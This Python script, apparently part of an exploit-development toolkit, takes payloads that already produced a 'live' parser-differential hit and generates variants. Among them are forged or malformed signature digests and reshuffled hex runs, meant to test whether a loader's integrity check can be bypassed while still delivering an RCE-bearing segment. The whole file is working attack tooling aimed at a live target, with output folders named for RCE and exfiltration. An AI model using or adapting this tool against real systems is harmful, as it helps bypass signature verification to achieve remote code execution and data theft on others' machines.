#!/usr/bin/env python3
"""Build a compact replay/minimization pack from a live parser-differential hit.

This does not discover the signing key. It takes an already-interesting payload
shape and emits a small follow-up manifest that can quickly distinguish:

* exact replay vs transient/session behavior
* first-vs-last hex-run parser choices
* whether the digest check is still reached after shrinking the wrapper
* whether the same bypass carries the RCE-bearing segment
"""
from __future__ import annotations

import argparse
import binascii
import hashlib
import json
import re
import shutil
import time
from pathlib import Path

HERE = Path(__file__).resolve().parent
OUT_ROOT = HERE / "hit-escalation-payloads"
HEX_RUN_RE = re.compile(rb"[0-9a-fA-F]{80,}")
HEX64_RE = re.compile(rb"[0-9a-fA-F]{64}")


def latest(pattern: str) -> Path:
    paths = sorted(HERE.glob(pattern))
    if not paths:
        raise SystemExit(f"no path matches {pattern}")
    return paths[-1]


def rel(path: Path) -> str:
    return str(path.relative_to(HERE))


def load_manifest(path: Path) -> list[dict]:
    data = json.loads(path.read_text(encoding="utf-8"))
    rows = data.get("selected") or data.get("payloads") or []
    out = []
    for rec in rows:
        if not isinstance(rec, dict):
            continue
        rec = dict(rec)
        rec["_manifest"] = rel(path)
        out.append(rec)
    return out


def read_body(rec: dict) -> bytes | None:
    raw = rec.get("selected_file") or rec.get("body_file") or rec.get("payload_file")
    if not raw:
        return None
    path = Path(str(raw))
    if not path.is_absolute():
        path = HERE / path
    if not path.exists():
        return None
    return path.read_bytes()


def body_sha(body: bytes) -> str:
    return hashlib.sha256(body).hexdigest()


def clean_label(label: str) -> str:
    keep = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789-_"
    return "".join(ch if ch in keep else "_" for ch in label)[:120]


def hit_refs_from_summary(path: Path) -> list[str]:
    try:
        data = json.loads(path.read_text(encoding="utf-8"))
    except Exception:
        return []
    refs: list[str] = []
    for found in data.get("found", []) or []:
        row = found.get("row", {}) if isinstance(found, dict) else {}
        for key in ("payload_path", "payload_file"):
            val = row.get(key)
            if isinstance(val, str) and val:
                refs.append(val)
        note = row.get("note")
        if isinstance(note, str) and note.startswith("{"):
            try:
                note_obj = json.loads(note)
            except Exception:
                note_obj = {}
            for key in ("selected_file", "body_sha256", "label"):
                val = note_obj.get(key)
                if isinstance(val, str) and val:
                    refs.append(val)
    return refs


def select_seed_rows(rows: list[dict], args: argparse.Namespace) -> list[dict]:
    wanted: set[str] = set(args.ref or [])
    if args.hit_summary:
        wanted.update(hit_refs_from_summary(Path(args.hit_summary)))
    if args.from_latest_hit:
        for path in sorted((HERE / "live-rce-exfil-output").glob("*/summary.json"), reverse=True):
            refs = hit_refs_from_summary(path)
            if refs:
                wanted.update(refs)
                break

    selected: list[dict] = []
    if wanted:
        for rec in rows:
            body = read_body(rec)
            sha = body_sha(body) if body is not None else ""
            fields = {
                str(rec.get("label", "")),
                str(rec.get("selected_file", "")),
                str(rec.get("body_file", "")),
                str(rec.get("body_sha256", "")),
                sha,
            }
            if fields & wanted:
                selected.append(rec)
    if not selected:
        selected = rows[: args.top]
    return selected[: args.top]


def add_payload(
    generated: list[dict],
    seen: set[str],
    out_dir: Path,
    seed: dict,
    label_suffix: str,
    body: bytes,
    note: str,
) -> None:
    digest = body_sha(body)
    if digest in seen:
        return
    seen.add(digest)
    seed_label = clean_label(str(seed.get("label", "seed")))
    label = clean_label(f"{seed_label}__{label_suffix}")
    path = out_dir / "payloads" / f"{len(generated):03d}_{label}.bak"
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_bytes(body)
    rec = {
        "label": label,
        "selected_file": rel(path),
        "loader_target": seed.get("loader_target", "rce_escalation"),
        "rce_variant": seed.get("rce_variant", ""),
        "verifier_decoder": seed.get("verifier_decoder", ""),
        "loader_decoder": seed.get("loader_decoder", ""),
        "body_len": len(body),
        "body_sha256": digest,
        "source_seed_label": seed.get("label"),
        "source_seed_file": seed.get("selected_file") or seed.get("body_file"),
        "source_manifest": seed.get("_manifest"),
        "note": note,
    }
    generated.append(rec)


def split_digest_variants(inner: bytes) -> list[tuple[str, bytes, str]]:
    if len(inner) < 64:
        return []
    b64ish = inner[:-64]
    digest = inner[-64:]
    if not HEX64_RE.fullmatch(digest):
        return []
    return [
        ("inner_digest_allzero", binascii.hexlify(b64ish + b"0" * 64), "same b64ish with all-zero digest"),
        ("inner_digest_empty", binascii.hexlify(b64ish), "same b64ish with empty/falsy digest"),
        ("inner_digest_short63", binascii.hexlify(b64ish + digest[:63]), "same b64ish with 63-char digest"),
        ("inner_digest_long65", binascii.hexlify(b64ish + digest + b"0"), "same b64ish with 65-char digest"),
        ("inner_digest_nonhex", binascii.hexlify(b64ish + b"Z" * 64), "same b64ish with non-hex digest text"),
    ]


def add_hex_run_reductions(generated: list[dict], seen: set[str], out_dir: Path, seed: dict, body: bytes) -> None:
    runs = [m.group(0) for m in HEX_RUN_RE.finditer(body)]
    if not runs:
        return
    for idx, run in enumerate(runs[:4]):
        if len(run) % 2:
            continue
        add_payload(generated, seen, out_dir, seed, f"hexrun{idx}_only", run, "single extracted outer hex run")
        try:
            inner = binascii.unhexlify(run)
        except Exception:
            inner = b""
        for suffix, variant_body, note in split_digest_variants(inner):
            add_payload(generated, seen, out_dir, seed, f"hexrun{idx}_{suffix}", variant_body, note)

    if len(runs) >= 2:
        first, last = runs[0], runs[-1]
        combos = [
            ("first_last_lf", first + b"\n" + last, "first and last hex runs separated by LF"),
            ("last_first_lf", last + b"\n" + first, "last and first hex runs separated by LF"),
            ("first_last_crlf", first + b"\r\n" + last, "first and last hex runs separated by CRLF"),
            ("form_first_last", b"save=" + first + b"&alt=" + last, "form-style first/last wrapper"),
            ("json_first_last", b'{"save":"' + first + b'","alt":"' + last + b'"}', "JSON-style first/last wrapper"),
        ]
        for suffix, variant_body, note in combos:
            add_payload(generated, seen, out_dir, seed, suffix, variant_body, note)


def add_generic_reductions(generated: list[dict], seen: set[str], out_dir: Path, seed: dict, body: bytes) -> None:
    add_payload(generated, seen, out_dir, seed, "exact_replay", body, "exact live-hit replay candidate")
    stripped = body.strip()
    if stripped != body:
        add_payload(generated, seen, out_dir, seed, "stripped_outer_ws", stripped, "outer whitespace stripped")
    add_payload(generated, seen, out_dir, seed, "append_lf", body + b"\n", "exact body with trailing LF")
    add_payload(generated, seen, out_dir, seed, "append_nul", body + b"\x00", "exact body with trailing NUL")
    if body.startswith(b"0x"):
        add_payload(generated, seen, out_dir, seed, "strip_0x_prefix", body[2:], "leading 0x stripped")
    elif HEX_RUN_RE.fullmatch(body):
        add_payload(generated, seen, out_dir, seed, "add_0x_prefix", b"0x" + body, "leading 0x added")


def main() -> int:
    parser = argparse.ArgumentParser()
    parser.add_argument("--manifest", default="", help="source manifest; defaults to latest superqueue")
    parser.add_argument("--top", type=int, default=16)
    parser.add_argument("--ref", action="append", default=[], help="label/path/sha from a live hit to select")
    parser.add_argument("--hit-summary", default="", help="live-rce-exfil summary.json containing found[]")
    parser.add_argument("--from-latest-hit", action="store_true")
    args = parser.parse_args()

    manifest = Path(args.manifest) if args.manifest else latest("live-superqueue-payloads/*/manifest.json")
    if not manifest.is_absolute():
        manifest = HERE / manifest
    rows = load_manifest(manifest)
    seeds = select_seed_rows(rows, args)

    out_dir = OUT_ROOT / time.strftime("%Y%m%d-%H%M%S")
    out_dir.mkdir(parents=True, exist_ok=True)
    generated: list[dict] = []
    seen: set[str] = set()

    for seed in seeds:
        body = read_body(seed)
        if body is None:
            continue
        add_generic_reductions(generated, seen, out_dir, seed, body)
        add_hex_run_reductions(generated, seen, out_dir, seed, body)

    manifest_obj = {
        "source_manifest": rel(manifest),
        "seed_count": len(seeds),
        "selected_count": len(generated),
        "selected": generated,
    }
    (out_dir / "manifest.json").write_text(json.dumps(manifest_obj, ensure_ascii=False, indent=2), encoding="utf-8")
    lines = [
        "# live_hit_escalator",
        "",
        f"source_manifest: `{rel(manifest)}`",
        f"seed_count: {len(seeds)}",
        f"selected_count: {len(generated)}",
        "",
    ]
    for rec in generated[:160]:
        lines.append(
            f"- `{rec['label']}` len={rec['body_len']} sha={rec['body_sha256'][:12]} "
            f"seed=`{rec.get('source_seed_label')}` note={rec.get('note')}"
        )
    (out_dir / "manifest.md").write_text("\n".join(lines) + "\n", encoding="utf-8")
    shutil.copy2(manifest, out_dir / "source-manifest.json")
    print("\n".join(lines))
    return 0 if generated else 1


if __name__ == "__main__":
    raise SystemExit(main())
